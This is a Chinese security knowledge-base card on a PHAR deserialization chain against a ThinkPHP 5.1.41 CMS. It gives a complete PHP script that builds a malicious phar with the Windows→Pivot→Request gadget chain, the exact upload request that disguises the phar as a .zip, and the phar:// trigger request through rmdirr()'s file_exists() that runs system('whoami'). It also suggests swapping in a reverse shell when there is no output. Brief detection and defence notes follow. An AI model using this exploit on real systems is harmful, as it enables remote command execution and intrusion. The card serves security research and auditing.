---
id: web-php-deserialization-phar-file-exists-rmdirr-zip-upload-thinkphp51-rce
title: PHAR 反序列化落地链：zip/txt 附件上传点投递 phar，删除目录方法 rmdirr() 内 file_exists 触发 ThinkPHP 5.1.41 链 RCE
type: scenario
domain: web
path: web/php/deserialization
technique: phar-upload-file-exists-rmdirr-thinkphp51-rce
aliases:
- ThinkPHP 5.1.41 phar 反序列化实战
- rmdirr file_exists phar
- zip 上传投递 phar
- phar 任意后缀
- 代码审计找 phar 触发点
tags:
- php
- thinkphp
- phar
- deserialization
- file-upload
- file-exists
- rmdir
- rce
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: ThinkPHP 5.1.41（原文标注该 CMS 内置版本存在反序列化漏洞）
verification:
  verified_by: verifier-V824
  verified_at: '2026-11-15T17:33:59+08:00'
  notes: 已对照原文与15图核对：README/图01标 thinkphp 5.1.41 且原文称该版本存在反序列化漏洞（affected_versions 按此保留）；图08/13 Update.php rmdirr 的 file_exists($dirname) 无固定前缀，入口 URL 与图15 payload 一致；图09 phar.readonly=Off（原文正文写 On 与配图矛盾，卡片按配图取 Off）、图10 phar metadata；图14 POST /admin.php/base/fileupload，phar2.zip 上传回显 /public/upload/images/628259c295370.zip，与卡片 PoC 一致；图15 响应含 whoami 输出 desktop-rorp4jp\12107。Gadget 链与库内已验证 TP5.1 链卡（Windows→Conversion→Request::__call→filterValue）一致。未实际执行 PoC。dedup：与 KiteCMS is_dir 触发、phar-read-image、TP5.0 写文件等仅同类不同链，dedup_review 理由成立。
---

## 一句话结论

一个 ThinkPHP 5.1.41 的开源 CMS 中，后台删除目录方法 `Update::rmdirr($dirname)` 先执行 `file_exists($dirname)` 且路径来自 URL、无固定前缀，攻击者把 metadata 为 TP5.1 Windows→Pivot→Request→filterValue gadget 链对象的 phar 文件伪装成 `.zip`，经一个只允许 zip/txt 的附件上传接口落地后，请求 `?dirname=phar://<落地路径>&id=whoami`，`file_exists()` 打开 phar 触发 metadata 反序列化，最终 `call_user_func('system', 'whoami')` 执行命令。

## 原理

- **phar 容器与扩展名无关**：`phar://` 包装器按文件内容（stub 中的 `__HALT_COMPILER(); ?>` 与 manifest）识别 phar 归档，不要求 `.phar` 后缀，`.zip`、`.txt`、`.jpg` 均可承载；触发条件是"文件能被上传落地、路径可知、且被带 `phar://` 前缀传给支持 stream wrapper 的文件函数"。
- **目标无需特殊 php.ini**：仅本机生成 phar 时需要 `phar.readonly=Off`；目标服务器在 PHP 8.0 之前打开 phar 时会自动反序列化 manifest 中的 metadata。
- **触发点（本案）**：`app/admin/controller/Update.php` 的 `public function rmdirr($dirname)`，第 411 行 `if (!file_exists($dirname)) { return false; }`。`$dirname` 直接取自 URL 参数且未拼接固定前缀，攻击者可令其为 `phar://...`；`file_exists()` 支持 phar wrapper，一打开归档就反序列化 metadata，魔术方法链启动。
- **Gadget 链**：与 ThinkPHP 5.1 既有链完全一致——`think\process\pipes\Windows::__destruct()` → `removeFiles()` → `file_exists()` 把 `$files` 元素（Pivot）当字符串 → `Pivot` 继承 `Model` 的 `Conversion::__toString()` → `toJson()` → `toArray()` → `getAttr()` 返回 `Request` 对象并调用不存在的 `visible()` → `Request::__call()` 经 `hook['visible'] => [$this,'isAjax']` 转入 `isAjax()` → `param($this->config['var_ajax'])` → `input()` → `filterValue()` → `array_walk_recursive` + `call_user_func('system', $value)`；`config['var_ajax']` 必须为空串，使 `param('')` 把真实 GET 参数（`id=whoami`）合并进数据并进入 `filterValue`。
- **为什么图片上传不通而 zip 通**：原文黑盒试 `phar.jpg` 头像上传被拒（MIME/文件头等图片校验），加图片文件头又会按原文说法破坏 phar 格式；白盒审计发现 `/admin.php/base/fileupload` 只限制 zip、txt 等扩展名，于是 `phar2.zip` 上传成功并回显路径，形成完整攻击链。
- **入口排查方法（原文）**：PHP 反序列化触发点通常是 `unserialize()`、session 反序列化（`session.serialize_handler`）、phar 三条路；前两者要结合路由判断函数是否可达，phar 则全局搜 `is_file/is_dir/file_exists` 等文件函数，找参数可控且无固定前缀的调用点。

## 触发条件

- 目标 CMS 使用 ThinkPHP 5.1.41（原文标注该版本存在反序列化链），PHP 7.x（PHP 8.0 起 phar metadata 默认不反序列化）。
- 存在可控路径参数直达文件函数、且路径未拼接固定可信前缀（本例 `admin.php/update/rmdirr` 的 `dirname`；该类方法通常挂后台，需要后台会话或本身未鉴权）。
- 存在允许 zip/txt 等宽松扩展名的上传点（本例 `/admin.php/base/fileupload`），且响应返回落地路径；或图片上传不校验内容。
- 攻击者能访问/已知 phar 的落地路径。

## 利用步骤

1. 本机开启 `phar.readonly=Off`，按既有 TP5.1 对象图生成 phar：`Windows.files=[Pivot]`，`Pivot` 的 `append={'ethan'=>['dir','calc']}`、`data={'ethan'=>new Request}`，`Request.filter='system'`、`hook={'visible'=>[$this,'isAjax']}`、`config={'var_ajax'=>''}`；stub 为 `<?php __HALT_COMPILER(); ?>`，`setMetadata(new Windows())`。
2. 找落地点：黑盒图片上传失败（`phar.jpg` 被 MIME/文件头校验拒绝）；改白盒审计上传接口，找到允许 zip/txt 的 `/admin.php/base/fileupload`，构造 multipart：`file=phar2.zip`（即 phar 文件改名）、`upurl=/public/upload/images`、`id=titlepic`，上传成功返回 `photo=/public/upload/images/<hash>.zip`。
3. 触发反序列化：`GET /admin.php/update/rmdirr?dirname=phar://public/upload/images/<hash>.zip&id=whoami`。`file_exists()` 打开 phar → Windows 析构 → Pivot `__toString` → Request `__call/isAjax/param/input/filterValue` → `system('whoami')`。
4. 原文截图中响应出现 `desktop-rorp4jp\12107`（主机名\用户名，whoami 输出），确认命令执行；无回显时把 `system` 换成写文件/反弹 shell，或改用其他会被 `param` 合并的 GET 参数名携带命令。

## PoC

phar 生成（原文脚本整理，属性可见性需与目标版本一致）：

```php
<?php
namespace think\process\pipes {
    class Windows {
        private $files = [];
        public function __construct() { $this->files = [new \think\model\Pivot()]; }
    }
}
namespace think\model {
    class Pivot extends \think\Model {}
}
namespace think {
    abstract class Model {
        protected $append = [];
        private $data = [];
        function __construct() {
            $this->append = ["ethan" => ["dir", "calc"]];
            $this->data = ["ethan" => new Request()];
        }
    }
    class Request {
        protected $hook = [];
        protected $filter = "system";
        protected $config = [];
        function __construct() {
            $this->filter = "system";
            $this->config = ["var_ajax" => ""];
            $this->hook = ["visible" => [$this, "isAjax"]];
        }
    }
}
namespace {
    $phar = new \Phar("phar.phar");
    $phar->startBuffering();
    $phar->setStub("<?php __HALT_COMPILER(); ?>");
    $phar->setMetadata(new \think\process\pipes\Windows());
    $phar->addFromString("test.txt", "test");
    $phar->stopBuffering();
}
```

```text
# 1. 附件上传（phar 改名 phar2.zip）
POST /admin.php/base/fileupload
Content-Type: multipart/form-data; boundary=...
  file=phar2.zip; upurl=/public/upload/images; id=titlepic
# 响应: {"code":1,"photo":"/public/upload/images/628259c295370.zip",...}

# 2. 触发 file_exists(phar://...)，system 执行 whoami
GET /admin.php/update/rmdirr?dirname=phar://public/upload/images/628259c295370.zip&id=whoami
```

## 变体与关联

- gadget 链本体与利用限制详见 [[web-php-deserialization-thinkphp51-windows-conversion-request-isajax-filtervalue-rce]]；本卡新增的是 phar 投递方式与 `file_exists` 触发面。
- 同类"上传 phar + 文件函数触发 TP5 链"的其他 sink：`is_dir`（KiteCMS，[[web-php-deserialization-kitecms-phar-is-dir-upload-path-thinkphp5-rce]]）、`fileowner`（[[web-php-deserialization-fileowner-phar-trigger-photogallery]]）、`getimagesize`（[[web-php-deserialization-xunruicms-qrcode-getimagesize-phar-ci4-system]]）。
- 图片校验严格时，改找附件/备份导入/解压等允许 zip 的上传点，或用 `GIF89a` 作 phar stub 过文件头检测（[[web-php-deserialization-phar-gif8-stub-inner-php-suffix-bypass]]）；原文称加图片头会破坏格式，实际是否可行取决于校验实现。
- 无 phar 上传点时，可检查 `unserialize()` 入口是否被路由可达、session 序列化处理器是否可切换（原文的入口排查三条路）。

## 检测与防御

- 检测：请求参数中出现 `phar://`；上传目录出现含 `__HALT_COMPILER();` 的 zip/jpg 等文件；ThinkPHP 5.1 应用响应异常出现命令输出或框架报错页；审计中重点关注目录删除/文件检测类方法对 URL 参数直接调用 `file_exists/is_file/is_dir` 的代码。
- 防御：文件函数参数白名单化并拼接固定前缀（`basename`、`realpath`、固定目录前缀，禁止 stream wrapper）；上传内容做真实类型检测（不只查扩展名/MIME），上传目录不可 Web 直接解析；升级 PHP 8.0+ 关闭 phar metadata 自动反序列化；升级/移除 ThinkPHP 5.1 高危 gadget 类。
